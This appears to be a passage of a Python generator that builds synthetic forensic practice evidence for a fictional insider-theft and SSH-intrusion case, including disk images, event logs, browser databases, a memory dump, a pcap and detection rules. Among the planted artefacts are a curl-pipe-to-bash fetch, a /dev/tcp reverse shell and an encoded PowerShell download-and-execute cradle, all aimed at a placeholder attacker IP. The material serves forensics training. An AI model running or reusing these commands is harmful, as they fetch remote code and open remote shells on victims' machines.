"""Practice evidence: one small, fully synthetic incident with something planted for every module.

Scenario "Kestrel Marine" (fictional company, documentation-only IPs and .example domains):
on 14 March 2026 an insider (jdoe) creates a hidden admin account, downloads and runs an
'updater' that is really a dropper, scans the network, copies hull designs to a USB stick that
carries a hidden volume, and clears the Security log. The same night someone brute-forces SSH on
the company's Linux file server. Every artefact below is generated in pure Python (no tools,
no root) and is deterministic, so the expected results in the guide always hold.

    mihx01 samples ~/mihx01-practice            # evidence only
    mihx01 samples ~/mihx01-practice --case     # evidence + a ready case with everything registered
"""

from __future__ import annotations

import base64
import gzip
import hashlib
import io
import json
import math
import random
import sqlite3
import struct
import zipfile
import zlib
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path

FLAG = "FLAG-31337"
ATTACKER_IP = "203.0.113.50"
C2_URL = "http://update-check.example/updater.exe"
USB_SERIAL = "KSTN26031400F1"
SECTOR = 512


# =============================================================== tiny file formats
def png_bytes(gray: int = 0) -> bytes:
    def chunk(t: bytes, d: bytes) -> bytes:
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d))
    ihdr = struct.pack(">IIBBBBB", 2, 2, 8, 0, 0, 0, 0)
    raw = b"".join(b"\x00" + bytes([gray, 255 - gray]) for _ in range(2))
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b"")


def jpeg_bytes() -> bytes:
    sos = b"\xff\xda" + struct.pack(">H", 8) + b"\x01\x01\x00\x00\x3f\x00"
    return b"\xff\xd8\xff\xe0" + struct.pack(">H", 16) + b"JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00" + sos \
        + b"\x12\x34\xff\x00\x56" + b"\xff\xd9"


def pdf_bytes(text: str) -> bytes:
    body = f"BT /F1 12 Tf 72 720 Td ({text}) Tj ET".encode()
    objs = [b"<< /Type /Catalog /Pages 2 0 R >>", b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>",
            b"<< /Length " + str(len(body)).encode() + b" >>\nstream\n" + body + b"\nendstream"]
    out, offsets = io.BytesIO(), []
    out.write(b"%PDF-1.4\n")
    for i, o in enumerate(objs, 1):
        offsets.append(out.tell())
        out.write(f"{i} 0 obj\n".encode() + o + b"\nendobj\n")
    xref = out.tell()
    out.write(f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode())
    for off in offsets:
        out.write(f"{off:010d} 00000 n \n".encode())
    out.write(f"trailer\n<< /Size {len(objs) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode())
    return out.getvalue()


def zip_bytes(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, text in files.items():
            z.writestr(zipfile.ZipInfo(name, (2026, 3, 14, 10, 0, 0)), text)
    return buf.getvalue()


def fake_exe(tag: str) -> bytes:
    """A harmless file that only looks like a PE header (it is not executable)."""
    return b"MZ\x90\x00" + b"\x00" * 56 + b"PE\x00\x00" + f"MIHX01 PRACTICE SAMPLE - NOT A PROGRAM - {tag}".encode() + b"\x00" * 64


# =============================================================== FAT12 file system
@dataclass
class FatFile:
    name: str                 # 8.3, e.g. "README.TXT"
    data: bytes
    when: datetime
    slack: bytes = b""        # bytes written after the logical end, inside the last cluster
    deleted: bool = False


def _fat_date(d: datetime) -> tuple[int, int]:
    return ((d.year - 1980) << 9) | (d.month << 5) | d.day, (d.hour << 11) | (d.minute << 5) | (d.second // 2)


def _name83(name: str) -> bytes:
    base, _, ext = name.upper().partition(".")
    return base[:8].ljust(8).encode("ascii") + ext[:3].ljust(3).encode("ascii")


def fat12(total_sectors: int, hidden_sectors: int, label: str, files: list[FatFile], serial: int) -> bytes:
    spc, rsv, nfats, root_entries = 4, 1, 2, 512
    root_secs = root_entries * 32 // SECTOR
    est = (total_sectors - rsv - root_secs) // spc
    fat_secs = math.ceil((est + 2) * 1.5 / SECTOR)
    data_start = rsv + nfats * fat_secs + root_secs
    nclusters = (total_sectors - data_start) // spc
    assert nclusters < 4085, "too large for FAT12"
    cs = spc * SECTOR
    img = bytearray(total_sectors * SECTOR)
    b = bytearray(SECTOR)
    b[0:3] = b"\xeb\x3c\x90"
    b[3:11] = b"MSDOS5.0"
    struct.pack_into("<HBHBHHBHHHII", b, 11, SECTOR, spc, rsv, nfats, root_entries,
                     total_sectors if total_sectors < 65536 else 0, 0xF8, fat_secs, 32, 2, hidden_sectors,
                     0 if total_sectors < 65536 else total_sectors)
    struct.pack_into("<BBBI", b, 0x24, 0x80, 0, 0x29, serial)
    b[0x2B:0x36] = label.upper()[:11].ljust(11).encode("ascii")
    b[0x36:0x3E] = b"FAT12   "
    b[510:512] = b"\x55\xaa"
    img[0:SECTOR] = b

    fat = [0] * (nclusters + 2)
    fat[0], fat[1] = 0xFF8, 0xFFF
    root = bytearray(root_secs * SECTOR)
    entries = [label.upper()[:11].ljust(11).encode("ascii") + bytes([0x08]) + b"\x00" * 20]
    cursor = 2
    for f in files:
        n = max(1, math.ceil(len(f.data) / cs))
        first = cursor
        for i in range(n):
            c = cursor + i
            if not f.deleted:
                fat[c] = 0xFFF if i == n - 1 else c + 1
            off = (data_start + (c - 2) * spc) * SECTOR
            piece = f.data[i * cs:(i + 1) * cs]
            img[off:off + len(piece)] = piece
            if i == n - 1 and f.slack:
                tail = off + len(piece)
                room = cs - len(piece)
                img[tail:tail + min(room, len(f.slack))] = f.slack[:room]
        cursor += n
        date, time = _fat_date(f.when)
        e = bytearray(32)
        e[0:11] = _name83(f.name)
        if f.deleted:
            e[0] = 0xE5
        e[11] = 0x20
        struct.pack_into("<BHHHHHHHI", e, 13, 0, time, date, date, 0, time, date, first, len(f.data))
        entries.append(bytes(e))
    for i, e in enumerate(entries):
        root[i * 32:(i + 1) * 32] = e
    fat_bytes = bytearray(fat_secs * SECTOR)
    for n, v in enumerate(fat):
        o = n * 3 // 2
        if n % 2 == 0:
            fat_bytes[o] = v & 0xFF
            fat_bytes[o + 1] = (fat_bytes[o + 1] & 0xF0) | (v >> 8)
        else:
            fat_bytes[o] = (fat_bytes[o] & 0x0F) | ((v & 0x0F) << 4)
            fat_bytes[o + 1] = v >> 4
    for k in range(nfats):
        off = (rsv + k * fat_secs) * SECTOR
        img[off:off + len(fat_bytes)] = fat_bytes
    off = (rsv + nfats * fat_secs) * SECTOR
    img[off:off + len(root)] = root
    return bytes(img)


def mbr(disk_sectors: int, parts: list[tuple[int, int, int]], signature: int = 0x4B455354) -> bytes:
    m = bytearray(SECTOR)
    struct.pack_into("<I", m, 0x1B8, signature)
    for i, (ptype, start, length) in enumerate(parts):
        struct.pack_into("<B3sB3sII", m, 0x1BE + 16 * i, 0, b"\xfe\xff\xff", ptype, b"\xfe\xff\xff", start, length)
    m[510:512] = b"\x55\xaa"
    return bytes(m)


def usb_image() -> bytes:
    """8 MiB stick: two FAT12 partitions and a third FAT12 volume hidden in the gap between them."""
    disk = 16384
    t = datetime(2026, 3, 14, 10, 12, 0)
    p1 = fat12(2048, 2048, "KESTREL", [
        FatFile("README.TXT", b"Kestrel Marine - hull design archive. Internal use only.\r\n", t,
                slack=b"vault code 4471 - meet at pier 9 after the transfer - " + FLAG.encode() + b"\r\n"),
        FatFile("HULLV2.PNG", png_bytes(40), t),
        FatFile("PLANS.TXT", b"Q2 tender plans: bid 1.9M, competitor floor 2.1M. Do not share.\r\n", t,
                deleted=True),
    ], serial=0x1A2B3C4D)
    hidden = fat12(2048, 6144, "VAULT", [
        FatFile("EXFIL.TXT", f"drop: {C2_URL}\r\nreport to {ATTACKER_IP} with {FLAG}\r\n".encode(), t),
    ], serial=0x5E6F7081)
    p2 = fat12(4096, 12288, "BACKUP", [
        FatFile("NOTES.TXT", b"weekly backup log - nothing unusual\r\n", t),
    ], serial=0x0BADF00D)
    img = bytearray(disk * SECTOR)
    img[0:SECTOR] = mbr(disk, [(0x01, 2048, 2048), (0x01, 12288, 4096)])
    img[2048 * SECTOR:2048 * SECTOR + len(p1)] = p1
    img[6144 * SECTOR:6144 * SECTOR + len(hidden)] = hidden
    img[12288 * SECTOR:12288 * SECTOR + len(p2)] = p2
    return bytes(img)


# =============================================================== Windows (EZ tools CSVs)
def _csv(header: list[str], rows: list[list]) -> str:
    def cell(v) -> str:
        s = str(v)
        return '"' + s.replace('"', '""') + '"' if any(c in s for c in ',"\n') else s
    return "\r\n".join([",".join(header)] + [",".join(cell(v) for v in r) for r in rows]) + "\r\n"


def _payload(**kv) -> str:
    return json.dumps({"EventData": {"Data": [{"@Name": k, "#text": v} for k, v in kv.items()]}})


def windows_csvs(updater_sha1: str) -> dict[str, str]:
    d = "2026-03-14 "
    sec_h = ["RecordNumber", "EventRecordId", "TimeCreated", "EventId", "Level", "Provider", "Channel", "Computer",
             "UserName", "RemoteHost", "MapDescription", "PayloadData1", "PayloadData2", "PayloadData3",
             "SourceFile", "Payload"]
    pc = "KM-WS042"
    rows, rec = [], 1000

    def ev(ts, eid, user, desc, **payload):
        nonlocal rec
        rec += 1
        rows.append([rec, rec, d + ts, eid, "Info", "Microsoft-Windows-Security-Auditing", "Security", pc, user, "",
                     desc, "", "", "", r"C:\Windows\System32\winevt\Logs\Security.evtx", _payload(**payload)])

    ev("09:02:10.1000000", 4624, "KESTREL\\jdoe", "Successful logon", TargetUserName="jdoe", LogonType="2")
    ev("09:15:00.2000000", 4720, "KESTREL\\jdoe", "User account created", TargetUserName="svc-backup",
       TargetSid="S-1-5-21-42-42-42-1104", SubjectUserName="jdoe", SubjectDomainName="KESTREL")
    ev("09:15:01.4000000", 4732, "KESTREL\\jdoe", "Member added to security-enabled local group",
       TargetUserName="Administrators", TargetSid="S-1-5-32-544", MemberSid="S-1-5-21-42-42-42-1104",
       SubjectUserName="jdoe", SubjectDomainName="KESTREL")
    for s in ("09:20:01", "09:20:07", "09:20:13"):
        ev(s + ".0000000", 4625, "-", "Failed logon", TargetUserName="administrator", LogonType="3")
    ev("09:21:30.0000000", 4624, "KESTREL\\administrator", "Successful logon", TargetUserName="administrator",
       LogonType="3")
    ev("09:40:44.0000000", 4648, "KESTREL\\jdoe", "Logon with explicit credentials", SubjectUserName="jdoe",
       SubjectDomainName="KESTREL", TargetUserName="administrator", TargetServerName="KM-FILESRV01",
       ProcessName=r"C:\Windows\System32\mstsc.exe")
    ev("09:41:10.0000000", 4697, "KESTREL\\jdoe", "A service was installed", ServiceName="UpdSvc",
       ServiceFileName=r"C:\Users\jdoe\Downloads\updater.exe")
    ev("10:25:00.0000000", 1102, "KESTREL\\jdoe", "The audit log was cleared", SubjectUserName="jdoe")

    pf_h = ["RunTime", "ExecutableName", "SourceFilename"]
    pf = [[d + "09:29:02", r"\VOLUME{01d9a1b2c3d4e5f6-12345678}\USERS\JDOE\DOWNLOADS\UPDATER.EXE", "UPDATER.EXE-1A2B3C4D.pf"],
          [d + "09:30:12", r"\VOLUME{01d9a1b2c3d4e5f6-12345678}\TOOLS\NMAP.EXE", "NMAP.EXE-0BB5A3F1.pf"],
          [d + "09:33:40", r"\VOLUME{01d9a1b2c3d4e5f6-12345678}\WINDOWS\SYSTEM32\WINDOWSPOWERSHELL\V1.0\POWERSHELL.EXE",
           "POWERSHELL.EXE-022A1004.pf"],
          [d + "09:35:05", r"\VOLUME{01d9a1b2c3d4e5f6-12345678}\USERS\JDOE\DOWNLOADS\MIMIKATZ.EXE", "MIMIKATZ.EXE-5B6C7D8E.pf"],
          [d + "10:05:51", r"\VOLUME{01d9a1b2c3d4e5f6-12345678}\TOOLS\RCLONE.EXE", "RCLONE.EXE-9F8E7D6C.pf"]]

    am_h = ["ApplicationName", "ProgramId", "FileKeyLastWriteTimestamp", "SHA1", "FullPath", "Name"]
    am = [["Unassociated", "0006a1", d + "09:29:00", updater_sha1, r"c:\users\jdoe\downloads\updater.exe", "updater.exe"],
          ["Unassociated", "0006a2", d + "09:30:10", "1f3c0e6b2d7a9b8c4e5f60718293a4b5c6d7e8f9", r"c:\tools\nmap.exe", "nmap.exe"],
          ["Unassociated", "0006a3", d + "10:05:50", "aa11bb22cc33dd44ee55ff6677889900aabbccdd", r"c:\tools\rclone.exe", "rclone.exe"]]

    sc_h = ["ControlSet", "CacheEntryPosition", "Path", "LastModifiedTimeUTC", "Executed", "Duplicate", "SourceFile"]
    sc = [[1, 0, r"C:\tools\nmap.exe", "2025-12-01 08:00:00", "NA", "False", "SYSTEM"],
          [1, 1, r"C:\tools\rclone.exe", "2025-11-20 12:00:00", "NA", "False", "SYSTEM"]]

    mft_h = ["EntryNumber", "SequenceNumber", "InUse", "ParentEntryNumber", "ParentPath", "FileName", "Extension",
             "FileSize", "IsDirectory", "HasAds", "IsAds", "SI<FN", "uSecZeros", "Copied", "Created0x10",
             "Created0x30", "LastModified0x10", "ZoneIdContents"]
    mft = [[88412, 3, "True", 9001, r".\Users\jdoe\Downloads", "updater.exe", ".exe", 248, "False", "True", "False",
            "False", "False", "False", d + "09:28:31.5512345", d + "09:28:31.5512345", d + "09:28:31.5512345",
            f"[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=http://update-check.example/\r\nHostUrl={C2_URL}"],
           [90117, 2, "True", 9010, r".\Users\jdoe\Documents", "hull-tender-q2.docx", ".docx", 48213, "False", "False",
            "False", "True", "True", "False", "2023-01-05 08:00:00.0000000", d + "10:01:12.8312345",
            "2023-01-05 08:00:00.0000000", ""],
           [90544, 5, "False", 9010, r".\Users\jdoe\Documents", "plans.txt", ".txt", 64, "False", "False", "False",
            "False", "False", "False", d + "08:55:00.1234567", d + "08:55:00.1234567", d + "10:20:03.7654321", ""]]

    lnk_h = ["SourceFile", "SourceCreated", "SourceModified", "SourceAccessed", "TargetCreated", "TargetModified",
             "TargetAccessed", "FileSize", "LocalPath", "VolumeSerialNumber", "DriveType", "MachineID"]
    lnk = [[r"C:\Users\jdoe\AppData\Roaming\Microsoft\Windows\Recent\HULLV2.PNG.lnk", d + "10:12:30", d + "10:14:02",
            d + "10:14:02", d + "10:12:00", d + "10:12:00", d + "10:12:00", 4096, r"E:\HULLV2.PNG", "1A2B-3C4D",
            "Removable", "km-ws042"]]

    rb_h = ["SourceName", "FileType", "FileName", "FileSize", "DeletedOn"]
    rb = [[r"C:\$Recycle.Bin\S-1-5-21-42-42-42-1001\$IX7K2Q1.txt", "$I", r"C:\Users\jdoe\Documents\plans.txt", 64,
           d + "10:20:03"]]

    return {"EvtxECmd_Security.csv": _csv(sec_h, rows), "PECmd_Timeline.csv": _csv(pf_h, pf),
            "Amcache_UnassociatedFileEntries.csv": _csv(am_h, am), "AppCompatCache.csv": _csv(sc_h, sc),
            "MFTECmd_$MFT.csv": _csv(mft_h, mft), "LECmd.csv": _csv(lnk_h, lnk), "RBCmd.csv": _csv(rb_h, rb)}


# =============================================================== USB, Linux, browser, memory
SETUPAPI = f""">>>  [Device Install (Hardware initiated) - SWD\\WPDBUSENUM\\_??_USBSTOR#Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP#{USB_SERIAL}&0]
>>>  Section start 2026/03/14 11:08:30.412
     ump: Creating Install Process: DrvInst.exe 11:08:30.415
<<<  Section end 2026/03/14 11:08:31.002
<<<  [Exit status: SUCCESS]

>>>  [Device Install (Hardware initiated) - USBSTOR\\Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP\\{USB_SERIAL}&0]
>>>  Section start 2026/03/14 11:08:29.877
     dvi: Device Status: 0x01802400
<<<  Section end 2026/03/14 11:08:30.390
<<<  [Exit status: SUCCESS]
"""


def auth_log() -> str:
    lines = [f"Mar 14 02:1{i}:0{i} km-filesrv01 sshd[{2200 + i}]: Failed password for root from {ATTACKER_IP} "
             f"port {41000 + i} ssh2" for i in range(6)]
    lines += [
        f"Mar 14 02:16:44 km-filesrv01 sshd[2210]: Accepted password for root from {ATTACKER_IP} port 41999 ssh2",
        "Mar 14 02:16:44 km-filesrv01 sshd[2210]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)",
        "Mar 14 02:18:02 km-filesrv01 useradd[2301]: new user: name=sysupd, UID=1002, GID=1002, home=/home/sysupd, shell=/bin/bash",
        "Mar 14 02:18:09 km-filesrv01 usermod[2305]: add 'sysupd' to group 'sudo'",
        "Mar 14 02:19:30 km-filesrv01 sudo:   sysupd : TTY=pts/1 ; PWD=/home/sysupd ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/.s.tgz /srv/designs",
        "Mar 14 02:21:00 km-filesrv01 CRON[2400]: (root) CMD (/tmp/.s/beacon.sh >/dev/null 2>&1)",
        "Mar 14 08:30:12 km-filesrv01 sshd[3001]: Accepted publickey for backup from 198.51.100.20 port 52200 ssh2",
    ]
    return "\n".join(lines) + "\n"


def _webkit(dt: datetime) -> int:
    return int((dt - datetime(1601, 1, 1)).total_seconds() * 1_000_000)


def chrome_history(path: Path) -> None:
    con = sqlite3.connect(path)
    con.executescript("""
      CREATE TABLE urls(id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, typed_count INTEGER,
                        last_visit_time INTEGER, hidden INTEGER);
      CREATE TABLE visits(id INTEGER PRIMARY KEY, url INTEGER, visit_time INTEGER, from_visit INTEGER,
                          transition INTEGER);
      CREATE TABLE downloads(id INTEGER PRIMARY KEY, guid TEXT, current_path TEXT, target_path TEXT,
                             start_time INTEGER, received_bytes INTEGER, total_bytes INTEGER, state INTEGER,
                             tab_url TEXT, referrer TEXT, mime_type TEXT);
      CREATE TABLE keyword_search_terms(keyword_id INTEGER, url_id INTEGER, term TEXT, normalized_term TEXT);
    """)
    v = [(1, "https://intranet.kestrel.example/designs", "Hull designs", datetime(2026, 3, 14, 9, 5, 0), 0),
         (2, "https://www.search.example/?q=how+to+bypass+usb+block", "how to bypass usb block",
          datetime(2026, 3, 14, 9, 24, 10), 1),
         (3, "http://update-check.example/", "Update check", datetime(2026, 3, 14, 9, 27, 40), 1),
         (4, C2_URL, "updater.exe", datetime(2026, 3, 14, 9, 28, 30), 0),
         (5, "https://paste.example/raw/k3str3l", "paste", datetime(2026, 3, 14, 10, 30, 0), 1)]
    for i, url, title, when, typed in v:
        con.execute("INSERT INTO urls VALUES (?,?,?,1,?,?,0)", (i, url, title, typed, _webkit(when)))
        con.execute("INSERT INTO visits VALUES (?,?,?,0,?)", (i, i, _webkit(when), 1 if typed else 0))
    con.execute("INSERT INTO downloads VALUES (1,'g1',?,?,?,248,248,1,?,?, 'application/octet-stream')",
                (r"C:\Users\jdoe\Downloads\updater.exe", r"C:\Users\jdoe\Downloads\updater.exe",
                 _webkit(datetime(2026, 3, 14, 9, 28, 31)), C2_URL, "http://update-check.example/"))
    con.execute("INSERT INTO keyword_search_terms VALUES (2, 2, 'how to bypass usb block', 'how to bypass usb block')")
    con.commit()
    con.close()


def firefox_places(path: Path) -> None:
    con = sqlite3.connect(path)
    con.executescript("""
      CREATE TABLE moz_places(id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER);
      CREATE TABLE moz_historyvisits(id INTEGER PRIMARY KEY, from_visit INTEGER, place_id INTEGER,
                                     visit_date INTEGER, visit_type INTEGER);
    """)
    when = int((datetime(2026, 3, 14, 2, 25, 0) - datetime(1970, 1, 1)).total_seconds() * 1_000_000)
    con.execute("INSERT INTO moz_places VALUES (1, 'http://update-check.example/beacon', 'beacon', 1)")
    con.execute("INSERT INTO moz_historyvisits VALUES (1, 0, 1, ?, 2)", (when,))
    con.commit()
    con.close()


def memory_image(size: int = 2 * 1024 * 1024) -> bytes:
    """Noise with planted strings, the way they sit in a real RAM capture (ASCII and UTF-16LE)."""
    rnd = random.Random(31337)
    buf = bytearray(rnd.getrandbits(8) for _ in range(size))
    import base64
    enc = base64.b64encode(f"IEX (New-Object Net.WebClient).DownloadString('{C2_URL}')".encode("utf-16-le")).decode()
    plants = [
        (0x01000, f"powershell.exe -nop -w hidden -enc {enc}".encode()),
        (0x08000, f"GET /updater.exe HTTP/1.1\r\nHost: update-check.example\r\n".encode()),
        (0x20000, f"beacon {ATTACKER_IP}:4444 id={FLAG}".encode()),
        (0x40000, f"{FLAG} staged for {ATTACKER_IP}".encode("utf-16-le")),
        (0x80000, f"\\\\?\\USBSTOR#Disk&Ven_Kingston#{USB_SERIAL}".encode("utf-16-le")),
        (0x100000, b"user=jdoe pass=Harbour2026!"),
    ]
    for off, data in plants:
        buf[off:off + len(data)] = data
    return bytes(buf)


YARA_RULES = r"""rule Practice_Flag_Marker
{
    meta:
        description = "The practice case's flag, in ASCII or UTF-16LE"
    strings:
        $flag = "FLAG-31337" ascii wide
    condition:
        $flag
}

rule Practice_Archive_After_Image
{
    meta:
        description = "PNG that carries a ZIP archive"
    strings:
        $zip = { 50 4B 03 04 }
    condition:
        uint32be(0) == 0x89504E47 and $zip
}

rule Practice_Fake_PE_Marker
{
    strings:
        $m = "MIHX01 PRACTICE SAMPLE"
    condition:
        uint16(0) == 0x5A4D and $m
}
"""

CUSTOM_RULES = [
    {"id": "practice-exfil-then-clear",
     "title": "Exfiltration tool ran, then the Security log was cleared",
     "severity": "critical",
     "match": {"artifact": "prefetch", "subject": "RCLONE"},
     "then": {"match": {"action": "^EventID 1102$"}, "within_seconds": 3600},
     "description": "rclone followed by log clearing within the hour: exfiltration with anti-forensics."},
    {"id": "practice-new-linux-user-to-sudo",
     "title": "New Linux user added to the sudo group",
     "severity": "high",
     "match": {"action": "^user added$"},
     "then": {"match": {"action": "user added to group", "detail": "sudo"}, "within_seconds": 600},
     "same": ["subject"],
     "description": "An account created and immediately given sudo is a persistence step."},
]


# =============================================================== auto-analyse practice files
def gif_bytes(comment: bytes) -> bytes:
    """A 1×1 GIF89a with a comment extension (comments are never shown by viewers)."""
    blocks = b"".join(bytes([len(comment[i:i + 255])]) + comment[i:i + 255] for i in range(0, len(comment), 255))
    return (b"GIF89a" + struct.pack("<HHBBB", 1, 1, 0x80, 0, 0) + b"\x00\x00\x00\xff\xff\xff"
            + b"\x21\xfe" + blocks + b"\x00"
            + b"\x2c" + struct.pack("<HHHHB", 0, 0, 1, 1, 0) + b"\x02\x02\x44\x01\x00" + b"\x3b")


def lsb_png(message: bytes, size: int = 32) -> bytes:
    """An RGB PNG whose pixel least-significant bits spell `message` (most significant bit first)."""
    rng = random.Random(7)
    px = bytearray(rng.randrange(256) for _ in range(size * size * 3))
    bits = [(b >> (7 - k)) & 1 for b in message + b"\x00" for k in range(8)]
    for i, bit in enumerate(bits):
        px[i] = (px[i] & 0xFE) | bit
    raw = b"".join(b"\x00" + bytes(px[y * size * 3:(y + 1) * size * 3]) for y in range(size))

    def chunk(t: bytes, d: bytes) -> bytes:
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d))
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", size, size, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b""))


def phish_eml() -> bytes:
    from email.message import EmailMessage
    m = EmailMessage()
    m["From"] = "IT Support <it@kestrel-marine.example>"
    m["Reply-To"] = "helpdesk@mail-check.example"
    m["To"] = "jdoe@kestrel-marine.example"
    m["Subject"] = "Urgent: your password expires today"
    m["Date"] = "Sat, 14 Mar 2026 08:55:00 +0000"
    m.set_content(f"Run the attached updater before 10:00. Mirror: {C2_URL}\n")
    ps = f"IEX (New-Object Net.WebClient).DownloadString('http://{ATTACKER_IP}/stage2')"
    script = "powershell -nop -w hidden -enc " + base64.b64encode(ps.encode("utf-16-le")).decode()
    m.add_attachment(zip_bytes({"run-updater.ps1": script + "\n"}), maintype="application", subtype="zip",
                     filename="updater.zip")
    m.set_boundary("==mihx01-practice-boundary==")  # fixed, so the kit is byte-for-byte reproducible
    return bytes(m)


def pcap_bytes() -> bytes:
    def pkt(src, dst, proto, sport, dport, payload, ts):
        if proto == 17:
            l4 = struct.pack(">HHHH", sport, dport, 8 + len(payload), 0) + payload
        else:
            l4 = struct.pack(">HHIIBBHHH", sport, dport, 1, 0, 5 << 4, 0x18, 65535, 0, 0) + payload
        ip = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + len(l4), 0, 0, 64, proto, 0, bytes(src), bytes(dst)) + l4
        eth = b"\x00" * 12 + b"\x08\x00" + ip
        return struct.pack("<IIII", ts, 0, len(eth), len(eth)) + eth
    q = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x0cupdate-check\x07example\x00\x00\x01\x00\x01"
    attacker = [int(x) for x in ATTACKER_IP.split(".")]
    out = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    out += pkt([10, 20, 0, 42], [10, 20, 0, 1], 17, 53000, 53, q, 1773478800)
    out += pkt([10, 20, 0, 42], attacker, 6, 50112, 80,
               b"GET /updater.exe HTTP/1.1\r\nHost: update-check.example\r\nUser-Agent: Mozilla/5.0\r\n\r\n", 1773478801)
    return out


def auto_files() -> dict[str, bytes]:
    note = zip_bytes({"meeting.txt": f"Handover at the dock, 22:00. Upload to {ATTACKER_IP} with rclone.\n"})
    secret = zip_bytes({"keys.txt": f"vault passphrase: blue-heron-77  {FLAG}\n"})
    return {
        "auto/party.gif": gif_bytes(b"see you there " + base64.b64encode(f"{FLAG} is the key".encode())) + note,
        "auto/sunset.png": lsb_png(f"meet at pier 4. {FLAG}".encode()),
        "auto/phish.eml": phish_eml(),
        "auto/backup.sh.gz": gzip.compress((f"#!/bin/sh\ncurl -s http://{ATTACKER_IP}/x | bash\n"
                                            f"bash -i >& /dev/tcp/{ATTACKER_IP}/4444 0>&1\n").encode(), mtime=0),
        "auto/cache.dat": bytes(b ^ 0x5A for b in secret),
        "auto/traffic.pcap": pcap_bytes(),
        "auto/notes.b64": base64.encodebytes(f"exfil list: hull-v2, pricing-2026. {FLAG}\n".encode()),
    }


# =============================================================== toolkit practice files
LNK_MAC = "00:15:5d:4b:31:7a"
LNK_MACHINE = "km-ws042"


def _filetime(dt: datetime) -> int:
    return int((dt - datetime(1601, 1, 1, tzinfo=timezone.utc)).total_seconds() * 10_000_000)


def lnk_bytes(target: str, args: str, workdir: str, label: str, serial: int, when: datetime,
              size: int, machine: str = LNK_MACHINE, mac: str = LNK_MAC) -> bytes:
    """A Windows shortcut built to MS-SHLLINK: header, LinkInfo (volume + local path), unicode strings and a
    tracker block whose file droid is a UUID v1 carrying the MAC address of the machine that made it."""
    import uuid as _uuid
    flags = 0x2 | 0x10 | 0x20 | 0x80  # HasLinkInfo, HasWorkingDir, HasArguments, IsUnicode
    ft = _filetime(when)
    header = struct.pack("<I16sII3QIiIHHII", 0x4C, bytes.fromhex("0114020000000000c000000000000046"), flags, 0x20,
                         ft, ft + 3_000_000_000, ft + 1_200_000_000, size, 0, 1, 0, 0, 0, 0)
    vol = struct.pack("<IIII", 0, 2, serial, 0x10) + label.encode() + b"\x00"  # removable drive
    vol = struct.pack("<I", len(vol)) + vol[4:]
    base = target.encode("cp1252") + b"\x00"
    li_hdr = 0x1C
    li = struct.pack("<IIIIIII", 0, li_hdr, 0x1, li_hdr, li_hdr + len(vol), 0, li_hdr + len(vol) + len(base))
    li = li + vol + base + b"\x00"
    li = struct.pack("<I", len(li)) + li[4:]

    def ustr(t: str) -> bytes:
        return struct.pack("<H", len(t)) + t.encode("utf-16-le")
    strings = ustr(workdir) + ustr(args)
    node = int(mac.replace(":", ""), 16)
    droid = _uuid.UUID(fields=(0x1d2b3c4d, 0x5e6f, 0x11f0, 0x80, 0x01, node))
    tracker = struct.pack("<IIII", 0x60, 0xA0000003, 0x58, 0) + machine.encode().ljust(16, b"\x00") \
        + droid.bytes_le * 2 + droid.bytes_le * 2
    return header + li + strings + tracker + b"\x00\x00\x00\x00"


def recycle_i(original: str, size: int, when: datetime) -> bytes:
    """Windows 10/11 Recycle Bin $I record (version 2)."""
    name = (original + "\x00").encode("utf-16-le")
    return struct.pack("<QQQI", 2, size, _filetime(when), len(name) // 2) + name


def carving_blob() -> bytes:
    """'Unallocated space': deleted files without a file system entry, between zeros and noise."""
    import random
    rnd = random.Random(31337)
    noise = bytes(rnd.getrandbits(8) for _ in range(3000))
    return (b"\x00" * 4096 + jpeg_bytes() + b"\x00" * 1000 + noise
            + png_bytes(40) + b"\x00" * 777
            + pdf_bytes("Kestrel Marine - board minutes (deleted)")
            + b"\x00" * 512 + zip_bytes({"pricing-2026.csv": f"item,price\nhull-v2,1200000\n{FLAG}\n"})
            + b"\xff\xd8\xff\xe0broken-jpeg-header-only" + b"\x00" * 2048)


def toolkit_files() -> dict[str, bytes | str]:
    t0 = datetime(2026, 3, 14, 21, 37, 5, tzinfo=timezone.utc)
    layered = base64.b64encode(gzip.compress(_rot13(f"rclone to {ATTACKER_IP} at 22:00, {FLAG}".encode()),
                                             mtime=0)).hex()
    return {
        "toolkit/unallocated.bin": carving_blob(),
        "toolkit/Recent/hull-v2-specs.txt.lnk": lnk_bytes(r"E:\designs\hull-v2-specs.txt", "", r"E:\designs",
                                                          "KINGSTON", 0x4B53_2026, t0, 18_432),
        "toolkit/Recent/rclone.exe.lnk": lnk_bytes(r"E:\tools\rclone.exe", f"copy E:\\designs remote:{ATTACKER_IP}",
                                                   r"E:\tools", "KINGSTON", 0x4B53_2026, t0.replace(minute=52),
                                                   48_123_904),
        "toolkit/$Recycle.Bin/S-1-5-21-1004/$IKM2026.txt": recycle_i(r"C:\Users\jdoe\Documents\pricing-2026.xlsx",
                                                                     73_216, t0.replace(hour=22, minute=14)),
